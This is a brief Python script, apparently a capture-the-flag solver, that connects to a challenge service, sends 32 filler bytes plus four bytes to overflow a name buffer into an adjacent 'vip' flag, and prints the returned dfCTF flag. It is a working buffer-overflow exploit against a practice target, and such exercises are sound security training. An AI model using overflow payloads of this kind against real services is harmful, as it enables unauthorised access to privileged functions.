"""Usage: python solve.py [host] [port]"""

import re
import socket
import sys

host = sys.argv[1] if len(sys.argv) > 1 else "localhost"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 9001

with socket.create_connection((host, port), timeout=10) as connection:
    # 32 bytes fill the name. The next 4 land in vip, which only has to be non-zero.
    connection.sendall(b"A" * 32 + b"\x01\x00\x00\x00")
    reply = b""
    while chunk := connection.recv(4096):
        reply += chunk
print(re.search(rb"dfCTF\{.*?\}", reply).group().decode())
